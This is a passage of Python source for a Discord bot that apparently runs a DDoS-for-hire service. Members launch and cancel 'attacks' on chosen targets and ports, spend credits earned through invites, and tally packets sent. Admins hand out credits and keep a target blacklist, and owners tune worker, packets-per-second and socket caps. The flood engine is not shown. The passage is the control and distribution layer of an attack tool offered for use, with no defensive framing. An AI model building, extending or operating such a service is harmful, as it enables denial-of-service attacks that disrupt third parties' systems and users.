            await i.response.send_message(embed=e_info("Nothing running"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Running", "\n".join(
            f"`#{r['id']}` {r['target']}:{r['port']} `{r['method']}`" for r in rows)), ephemeral=True)

    @app_commands.command(name="cancel", description="Stop an attack")
    async def cancel(self, i, attack_id: int):
        r = self.bot.db.one("SELECT * FROM attacks WHERE id=?", (attack_id,))
        if not r or r["user_id"] != i.user.id:
            await i.response.send_message(embed=e_err("Not yours"), ephemeral=True)
            return
        t = self.bot.tasks_map.get(attack_id)
        if t:
            t.cancel()
        await i.response.send_message(embed=e_ok("Stopped", f"#{attack_id}"), ephemeral=True)


class Admin(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    grp = app_commands.Group(name="credits", description="Give and take credits")

    @grp.command(name="give", description="Add credits")
    @admin_only()
    async def give(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.grant(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Given", f"{member.mention} +**{amount}**"))

    @grp.command(name="take", description="Remove credits")
    @admin_only()
    async def take(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 1000000]):
        self.bot.economy.take(member.id, amount, i.user.id)
        await i.response.send_message(embed=e_ok("Taken", f"{member.mention} -**{amount}**"))

    @grp.command(name="set", description="Set an exact balance")
    @admin_only()
    async def setbal(self, i, member: discord.Member, amount: app_commands.Range[int, 0, 10000000]):
        self.bot.economy.ensure(member.id)
        self.bot.db.setbal(member.id, amount)
        await i.response.send_message(embed=e_ok("Set", f"{member.mention} → **{amount}**"))

    @grp.command(name="reset", description="Back to start balance")
    @admin_only()
    async def reset(self, i, member: discord.Member):
        s = int(self.cfg.get("economy", "start_credits", default=50))
        self.bot.economy.ensure(member.id)
        self.bot.db.setbal(member.id, s)
        await i.response.send_message(embed=e_ok("Reset", f"{member.mention} → **{s}**"))

    @app_commands.command(name="userinfo", description="Everything about one member")
    @admin_only()
    async def userinfo(self, i, member: discord.Member):
        self.bot.economy.ensure(member.id)
        r = self.bot.db.user(member.id)
        a = self.bot.db.atk_totals(member.id)
        e = emb(f"Account — {member}")
        e.add_field(name="Credits", value=r["credits"])
        e.add_field(name="Earned", value=r["earned"])
        e.add_field(name="Spent", value=r["spent"])
        e.add_field(name="Invites", value=r["invites"])
        e.add_field(name="Attacks", value=a["t"])
        e.add_field(name="Packets", value=f"{a['p']:,}")
        e.add_field(name="Banned", value="yes" if r["banned"] else "no")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="audit", description="Recent admin actions")
    @admin_only()
    async def audit(self, i):
        rows = self.bot.db.audits(20)
        if not rows:
            await i.response.send_message(embed=e_info("Empty"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Audit", "\n".join(
            f"<t:{r['created_at']}:t> `{r['action']}` <@{r['actor_id']}> {r['detail']}"
            for r in rows)), ephemeral=True)

    @app_commands.command(name="announce", description="Post a message as the bot")
    @admin_only()
    async def announce(self, i, message: str):
        await i.channel.send(embed=e_info(f"{bname()} announcement", message))
        await i.response.send_message(embed=e_ok("Sent"), ephemeral=True)

    @app_commands.command(name="cleanup", description="Mark stuck attacks as stale")
    @admin_only()
    async def cleanup(self, i):
        n = self.bot.db.cleanup(3600)
        await i.response.send_message(embed=e_ok("Cleaned", f"`{n}` stuck attack(s) closed"),
                                      ephemeral=True)

    bl = app_commands.Group(name="blacklist", description="Blocked targets")

    @bl.command(name="add", description="Block a target")
    @admin_only()
    async def bl_add(self, i, target: str):
        try:
            h, _ = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)))
            return
        self.bot.db.bl_add(h, i.user.id)
        await i.response.send_message(embed=e_ok("Blocked", f"`{h}`"))

    @bl.command(name="remove", description="Unblock")
    @admin_only()
    async def bl_del(self, i, target: str):
        self.bot.db.bl_del(target.lower().strip())
        await i.response.send_message(embed=e_ok("Unblocked", target))

    @bl.command(name="list", description="Show the blocklist")
    @admin_only()
    async def bl_list(self, i):
        rows = self.bot.db.bl_all()
        await i.response.send_message(embed=emb("Blacklist",
            "\n".join(f"`{r['target']}`" for r in rows) or "empty"), ephemeral=True)


class Owner(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    g = app_commands.Group(name="owner", description="Owner controls")

    @g.command(name="brand", description="Change name, colour, logo")
    @owner_only()
    async def brand(self, i, name: str | None = None, color: str | None = None,
                    thumbnail: str | None = None):
        ch = []
        if name:
            self.cfg.set("brand", "name", value=name); ch.append("name")
        if color:
            try:
                int(color.lstrip("#"), 16)
                self.cfg.set("brand", "color", value=color); ch.append("colour")
            except ValueError:
                pass
        if thumbnail is not None:
            self.cfg.set("brand", "thumbnail", value=thumbnail); ch.append("logo")
        self.cfg.save()
        if ch:
            await self.bot.change_presence(activity=discord.Activity(
                type=discord.ActivityType.watching, name="/help · " + bname()))
        await i.response.send_message(embed=e_ok("Saved", ", ".join(ch) or "nothing"), ephemeral=True)

    @g.command(name="mode", description="Switch economy or free")
    @owner_only()
    @app_commands.choices(mode=[app_commands.Choice(name="economy", value="economy"),
                                app_commands.Choice(name="free", value="open")])
    async def mode(self, i, mode: app_commands.Choice[str]):
        self.cfg.set("access_mode", value=mode.value)
        self.cfg.save()
        await i.response.send_message(embed=e_ok("Mode changed", f"`{mode.value}`"))

    @g.command(name="limits", description="Change worker, packet and socket caps")
    @owner_only()
    async def limits(self, i, workers: int | None = None, pps: int | None = None,
                     sockets: int | None = None):
        if workers:
            self.cfg.set("engine", "max_workers", value=workers)
        if pps:
            self.cfg.set("engine", "max_pps", value=pps)
        if sockets:
            self.cfg.set("engine", "max_sockets", value=sockets)
        self.cfg.save()
        await i.response.send_message(embed=e_ok("Limits",
            f"workers `{self.cfg.get('engine', 'max_workers')}` · "
            f"pps `{self.cfg.get('engine', 'max_pps')}` · "
            f"sockets `{self.cfg.get('engine', 'max_sockets')}`"), ephemeral=True)

    @g.command(name="maintenance", description="Freeze or unfreeze")
    @owner_only()
    @app_commands.choices(state=[app_commands.Choice(name="on", value="on"),
                                 app_commands.Choice(name="off", value="off")])
    async def maint(self, i, state: app_commands.Choice[str], reason: str = ""):
        on = state.value == "on"
        self.cfg.set("maintenance", value=on)
        self.cfg.set("maintenance_reason", value=reason if on else "")
        self.cfg.save()
        if on:
            for t in list(self.bot.tasks_map.values()):
                t.cancel()
            self.bot.tasks_map.clear()
        await i.response.send_message(embed=(e_warn if on else e_ok)(
            "Maintenance " + state.value.upper(), reason or ""))

    @g.command(name="emergency", description="Instant freeze")
    @owner_only()
    async def emergency(self, i):
        self.cfg.set("maintenance", value=True)
        self.cfg.set("maintenance_reason", value="Emergency shutdown")
        self.cfg.save()
        for t in list(self.bot.tasks_map.values()):
            t.cancel()
        self.bot.tasks_map.clear()
        await i.response.send_message(embed=e_err("EMERGENCY OFF", "`/owner maintenance off` to resume"))

    @g.command(name="reload", description="Reload config and cogs")
    @owner_only()
    async def reload(self, i):
        await i.response.defer(ephemeral=True)
        self.cfg.load()
        fails = []
        for name in COGS:
            if self.bot.get_cog(name):
                try:
                    await self.bot.remove_cog(name)
                    await self.bot.add_cog(globals()[name](self.bot))
                except Exception as exc:
                    fails.append(f"{name}: {exc}")
        await i.followup.send(embed=e_ok("Reloaded", "\n".join(fails) or "ok"), ephemeral=True)

    @g.command(name="setrole", description="Set access and admin roles")
    @owner_only()
    async def setrole(self, i, access_role: discord.Role | None = None,
                      admin_role: discord.Role | None = None):
        if access_role:
            self.cfg.set("access_role_ids", value=[access_role.id])
        if admin_role:
            self.cfg.set("admin_role_ids", value=[admin_role.id])
        self.cfg.save()
        await i.response.send_message(embed=e_ok("Roles updated"), ephemeral=True)


class Monitor(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.last = 0.0
        self.tick.start()

    def cog_unload(self):
        self.tick.cancel()

    @tasks.loop(seconds=20)
    async def tick(self):
        mon = self.cfg.get("monitor", default={}) or {}
        if not mon.get("enabled", True):
            return
        cpu, ram = psutil.cpu_percent(interval=None), psutil.virtual_memory().percent
        if cpu < int(mon.get("cpu_threshold", 85)) and ram < int(mon.get("ram_threshold", 85)):
            return
        if time.time() - self.last < int(mon.get("cooldown", 900)):
            return
        self.last = time.time()
        body = f"CPU `{cpu:.1f}%` · RAM `{ram:.1f}%`\n`/owner emergency` to freeze"
        for oid in self.cfg.owner_ids:
            try:
                u = self.bot.get_user(oid) or await self.bot.fetch_user(oid)
                await u.send(embed=e_warn("Server under load", body))
            except Exception:
                pass

    @tick.before_loop
    async def before(self):
        await self.bot.wait_until_ready()
        psutil.cpu_percent(interval=None)


class Invites(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg, self.cache = bot, bot.cfg, {}

    async def prime(self, g):
        try:
            self.cache[g.id] = {x.code: (x.uses or 0) for x in await g.invites()}
        except Exception:
            pass

    @commands.Cog.listener()
    async def on_ready(self):
        for g in self.bot.guilds:
            await self.prime(g)

    @commands.Cog.listener()
    async def on_guild_join(self, g):
        await self.prime(g)

    @commands.Cog.listener()
    async def on_member_join(self, m):
        if m.bot:
            return
        self.bot.economy.ensure(m.id)
        before = self.cache.get(m.guild.id, {})
        try:
            invs = await m.guild.invites()
        except Exception:
            invs = []
        who = None
        for inv in invs:
            old = before.get(inv.code)
            if old is not None and (inv.uses or 0) > old:
                who = inv.inviter
                break
        self.cache[m.guild.id] = {x.code: (x.uses or 0) for x in invs}
        if not who or who.bot or who.id == m.id:
            return
        r = int(self.cfg.get("economy", "invite_reward", default=10))
        self.bot.db.invite(who.id)
        self.bot.economy.grant(who.id, r)


def main():
    global _BOT
    bot = Wacker()
    _BOT = bot
    if not bot.cfg.token:
        raise SystemExit("no token in config.json")
    try:
        bot.run(bot.cfg.token, log_handler=None)
    except discord.LoginFailure:
        raise SystemExit("invalid token")


if __name__ == "__main__":
    main()
